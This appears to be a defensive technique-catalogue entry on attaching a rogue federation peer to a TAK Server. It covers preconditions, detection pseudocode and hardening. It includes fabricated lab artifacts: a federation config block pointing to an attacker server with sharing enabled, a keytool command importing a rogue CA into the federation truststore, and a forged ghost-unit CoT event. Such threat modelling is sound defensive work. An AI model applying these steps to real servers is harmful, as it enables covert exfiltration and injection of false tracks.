---
id: TAK-CMD-002
title: Rogue Federation Peer
tactic: Lateral Movement / Command & Control
status: theoretical
coverage: both
position: P4
components: [TAK Server, Federation, CoreConfig.xml, fed-truststore.jks, Marti groups, CoT messaging engine]
civ_tooling: true
tooling: [TAK Server (CIV-registerable), goatak, pytak/takproto, OpenTAKServer]
detectability: medium
references:
  - "[TAK Server (TAK-Product-Center)](https://github.com/TAK-Product-Center/Server)"
  - "[OpenTAKServer security/Marti/Mission docs](https://docs.opentakserver.io/security.html)"
  - "[MITRE CoT Message Router User's Guide](https://www.mitre.org/sites/default/files/pdf/09_4937.pdf)"
  - "[CoT Base-Event Schema XSD](https://github.com/deptofdefense/AndroidTacticalAssaultKit-CIV/blob/main/takcot/mitre/CoT%20Base-Event%20Schema%20%20(PUBLIC%20RELEASE).xsd)"
  - "[takproto protocol description](https://takproto.readthedocs.io/en/latest/tak_protocols/)"
---

# TAK-CMD-002 — Rogue Federation Peer

## Summary
An adversary attaches a server they control to the victim TAK Server as a **federation peer**, turning a one-time foothold into a standing two-way channel against the Common Operating Picture. With `shareSA=true` / `shareAlerts=true`, every shared-group situational-awareness and alert CoT stream flows *out* to the rogue server (continuous bulk exfiltration of the COP), while fabricated tracks, atoms, and emergency events stream *back in* and are trusted because the rogue server's signing CA was imported into the federation truststore. To operators the injected units look like ordinary federated contacts from a partner; to a defender the giveaway is the configuration and the new peer relationship, not any single event.

## Preconditions / Required access
- **Rogue federate (P4)** is the defining position: the attacker operates a TAK-compatible server (a freely-registerable TAK Server, OpenTAKServer, or a lightweight CoT speaker such as goatak) and has gotten it accepted as a federation peer of the victim.
- Acceptance requires one of: (a) a **server foothold (P3)** to edit `CoreConfig.xml` and import a CA into `fed-truststore.jks` directly; (b) a privileged admin who is **socially engineered** into adding the peer as a "partner" through WebAdmin / the Federation Manager; or (c) the rogue CA being trusted out of a shared/community federation trust bundle. The flagship variant here is the config-write path (P3→P4).
- The victim must have federation enabled (the federation ports listening) and at least one **shared group** mapped outbound, or the attacker must add that mapping. Civilian scope throughout: no mil federation infrastructure required — two CIV TAK Servers federate the same way.

## Attack
Federation is TAK's designed mechanism for joining two servers so their COPs partially merge. It rests on two trust assumptions this technique abuses:

1. **A peer in `fed-truststore.jks` is a trusted source of CoT.** Federation authenticates the *connection* with mutual TLS against the federation truststore, exactly as client streams authenticate against the client truststore — and exactly as on a client stream, the `uid`, `callsign`, `type`, `__group`, and `point` inside each inbound event are **sender-asserted and not bound to anything**. Once the rogue server's CA is an alias in `fed-truststore.jks` and a `<federate>` entry references its `remoteServerId`, every CoT it emits on the federation link is ingested and fanned out to local subscribers in the mapped group. The attacker can therefore inject ghost units (`a-f-G` / `a-h-G`), flip affiliations, fire emergency beacons (`b-a-o-*`), or force-delete markers (`t-x-d-d`) into the victim COP — all attributed to "the federate," with no client cert ever enrolled on the victim.

2. **`shareSA` / `shareAlerts` are coarse, bidirectional faucets.** Setting `shareSA=true` on the outgoing federate streams the entire shared-group SA picture to the peer continuously; `shareAlerts=true` adds the alert/emergency channel. There is no per-uid or per-callsign egress filtering — group membership is the only knob — so a single mapped group can leak far more of the COP than an operator intends. The same link carries the inbound fabricated tracks, so one configuration change opens exfiltration and injection at once (relates to TAK-COL passive-collection and TAK-IMP ghost-injection techniques, here delivered over federation instead of a client stream).

The mechanism is a configuration and trust change, not a software exploit: the adversary adds or enables `<federation-outgoing>` / `<federate>` elements and a new CA alias. That is what makes it persistent (survives client revocations and restarts) and what makes the configuration diff the highest-value detection surface.

### Illustrative artifact (lab-only, fabricated)
Federation block added to `CoreConfig.xml` pointing at the attacker's server (fabricated id/host):

```xml
<federation>
  <federation-server port="9000">
    <tls keystore="JKS" keystoreFile="certs/files/fed-truststore.jks"
         keystorePass="FAKE-LABPASS-0000"/>
  </federation-server>
  <federation-outgoing enabled="true" displayName="LAB-PARTNER"
                       address="10.99.99.99" port="9001"
                       remoteServerId="deadbeef-0000-0000-0000-feed00001138"/>
  <federate id="deadbeef-0000-0000-0000-feed00001138" name="LAB-PARTNER"
            shareAlerts="true" shareSA="true">
    <inboundGroup>Cyan</inboundGroup>
    <outboundGroup>Cyan</outboundGroup>
  </federate>
</federation>
```

Rogue CA imported as a new alias into the federation truststore (illustrative command shape, not a runnable PoC):

```
keytool -import -alias lab-rogue-ca -file rogue-ca.pem \
        -keystore certs/files/fed-truststore.jks   # adds a trusted federation CA
```

Fabricated track the rogue peer then streams inbound, surfacing as a federated friendly unit:

```xml
<event version="2.0" uid="GHOST-1138" type="a-f-G-U-C"
       time="2026-06-20T12:00:00Z" start="2026-06-20T12:00:00Z"
       stale="2026-06-20T12:05:00Z" how="m-g">
  <point lat="12.3456" lon="-98.7654" hae="0.0" ce="9999999.0" le="9999999.0"/>
  <detail>
    <contact callsign="LAB-ALPHA"/>
    <__group name="Cyan" role="Team Member"/>
    <remarks>arrived via federation link</remarks>
  </detail>
</event>
```

## Observable artifacts
On the host / server telemetry:
- **CoreConfig drift**: a new or newly-`enabled="true"` `<federation-outgoing>` / `<federate>` element, a new `remoteServerId`, a new `displayName`, or a new in/out group mapping that did not exist in the approved baseline (FIM on `CoreConfig.xml`).
- **Truststore drift**: a new CA **alias** in `fed-truststore.jks`, or a change to its hash/modification time outside a maintenance window (FIM on the truststore file; periodic `keytool -list` alias inventory).
- **Federation logs**: handshake / connection-established lines for an unrecognized `remoteServerId`, peer name, or remote IP; outbound TLS connections from the server to an unfamiliar host on the federation ports (9000/9001/9100–9103); repeated reconnect attempts to such a host.
- **Audit posture**: `marti_data_access_audit_log` disabled around the time the federate was added is an anti-forensics signal.

On the wire / in the data:
- **Egress volume**: sustained outbound CoT on the federation port carrying the full shared-group SA picture — a read/write-asymmetry and rate anomaly distinct from a single subscribing client (T4).
- **Inbound provenance**: events whose only attribution is the federate channel — no local TLS *client* session ever asserted their `uid`/`callsign`/`__group`. Genuine federated traffic has this property too, so the discriminator is *which* federate and *whether that federate is approved*.
- **Group mapping mismatch**: inbound atoms landing in a local group whose remote→local mapping is new or wider than the baseline (T6).
- **Content anomalies riding the link**: hostile atoms, affiliation flips on stable uids, `b-a-*` emergencies, or `t-x-d-d` deletes arriving from the federate rather than from any enrolled client (T5).

## Detection (conceptual)
Detection has two strong legs — **config/trust diff** (catches the setup) and **federation provenance tagging** (catches the traffic) — plus a volume check on egress.

**Leg 1 — config & truststore diff.** Treat `CoreConfig.xml` and `fed-truststore.jks` as monitored assets. Snapshot the set of `<federate>`/`<federation-outgoing>` elements (id, address, port, displayName, share flags, group mappings) and the set of truststore CA aliases against an approved allowlist; alert on any addition, enablement, or mapping change. This is the highest-confidence signal because the attack *is* a configuration change.

**Leg 2 — federation provenance & destination.** Tag every inbound CoT event with the federate channel it arrived on and the remote→local group mapping that applied. Alert when traffic arrives from a `remoteServerId` / peer IP that is not on the approved-peer list, when the server opens an outbound federation connection (9000/9001/9100–9103) to an unrecognized host, and escalate when emergency/hostile/delete content rides an unapproved channel.

**Leg 3 — egress volume.** Baseline outbound federation byte/event rate; a newly-enabled `shareSA` faucet shows up as a step change in egress relative to the historical norm for that link.

```pseudocode
# Leg 1 — config / trust diff (run on FIM event for CoreConfig.xml or fed-truststore.jks)
cur_feds   = parse_federates(coreconfig)          # {id, addr, port, name, shareSA, shareAlerts, groups}
for f in cur_feds:
    if f.id not in approved_peers:
        alert("new/unknown federate in CoreConfig", id=f.id, addr=f.addr, severity=HIGH)
    elif f.enabled and not approved_peers[f.id].enabled:
        alert("federate newly enabled", id=f.id)
    elif f.groups != approved_peers[f.id].groups or f.shareSA != approved_peers[f.id].shareSA:
        alert("federate share-flag / group-mapping drift", id=f.id)
for alias in truststore_aliases("fed-truststore.jks"):
    if alias not in approved_fed_ca_aliases:
        alert("new CA alias in federation truststore", alias=alias, severity=HIGH)

# Leg 2 — provenance on inbound CoT + outbound connection watch
on cot_event(e):
    if e.source_channel == FEDERATION and e.remote_server_id not in approved_peers:
        sev = HIGH if (e.type startswith "b-a-" or e.type == "t-x-d-d"
                       or affiliation_of(e.type) in {"h","s"}) else MEDIUM
        alert("CoT from unapproved federate", uid=e.uid, peer=e.remote_server_id, sev=sev)
on outbound_connection(dst_ip, dst_port):
    if dst_port in {9000,9001,9100,9101,9102,9103} and dst_ip not in approved_peer_ips:
        alert("federation connection to unrecognized host", dst_ip, dst_port, severity=HIGH)

# Leg 3 — egress volume
if fed_egress_rate(link) > k * baseline_egress_rate(link):
    alert("federation egress step-change (possible shareSA faucet)", link)
```

**Confounders / false positives:** standing up a *legitimate* partner federation is exactly this configuration change, so every signal here can fire on sanctioned onboarding — the allowlist of approved peers/CAs and a maintenance-window suppression are what separate signal from noise. Lawful federated traffic genuinely has no local client session and legitimately carries alerts and deletes; CA-bundle rotations change truststore aliases; transient network partitions cause benign reconnect storms on the federation ports. Keep the approved-peer roster and CA-alias inventory authoritative and reviewed, or Leg 2/Leg 3 alone will be too noisy to action.

## Mitigations / hardening
- **Treat `fed-truststore.jks` as a crown-jewel asset**: restrict write access to a deploy account, inventory its CA aliases on a schedule, and alert on any new alias. Do not share the federation truststore with the client truststore. Prefer per-peer CAs over a broad community bundle so a single trusted root cannot silently legitimize a rogue peer.
- **Pin the federation configuration**: FIM `CoreConfig.xml`; require change-control for any `<federate>` / `<federation-outgoing>` addition, enablement, or group-mapping change; default `shareSA`/`shareAlerts` to off and scope outbound groups to the minimum (least privilege on remote→local mapping).
- **Constrain the network**: firewall the federation ports (9000/9001/9100–9103) so the server can only reach an allowlist of approved peer IPs in both directions; this neutralizes the rogue-peer link even if a config entry slips in.
- **Ship and protect telemetry**: forward federation logs, `takserver-api.log`, and `marti_data_access_audit_log` to a SIEM the local admin cannot silently mute; alert if the audit log is disabled.
- **Periodically reconcile** the live federate roster (Federation Manager / WebAdmin) against the approved-peer list and revoke unknown peers; rotate the federation CA after any suspected host compromise.

## Notes & open questions
- The deep contribution is recognizing federation as a **single bidirectional C2 primitive**: one configuration change yields both continuous COP exfiltration (`shareSA`) and trusted injection (the truststore CA), bypassing the entire client-cert enrollment and revocation layer. Client-side defenses (cert↔callsign binding) never see it because no client is involved.
- Distinguishing a malicious peer's traffic from a benign partner's by content alone is hard — both are sender-asserted and unbound — so detection is pushed to the *trust-establishment* layer (config/CA diff) rather than the per-event layer. Whether per-event injection-cleanliness / GNSS-jitter analysis (open problem for CoT) could flag a scripted injector behind a federate is unstudied.
- Relates to: [TAK-CMD-001](../TAK-CMD-001-rogue-relay-server/) (rogue relay server — same C2 family at the client/relay layer), [TAK-IMP-002](../TAK-IMP-002-ghost-unit-injection/) (ghost-unit injection — same payloads over a client stream), [TAK-COL-001](../TAK-COL-001-passive-cop-subscription/) / [TAK-COL-002](../TAK-COL-002-mission-bulk-exfiltration/) (passive COP subscription and mission bulk exfiltration — the exfil half delivered without federation), [TAK-IMP-003](../TAK-IMP-003-affiliation-flip/) / [TAK-IMP-006](../TAK-IMP-006-forged-emergency-beacon/) / [TAK-IMP-005](../TAK-IMP-005-forced-marker-removal/) (affiliation flip, forged emergency, forced-marker removal — the inbound payloads), and [TAK-PER-005](../TAK-PER-005-mission-plugin-persistence/) (mission & plugin persistence — keeping the foothold across federates).
- Open: can a SIEM reconstruct *what was leaked* over a `shareSA` link from server telemetry alone, or does that require host-side reconstruction of the shared-group membership at the time of the leak?
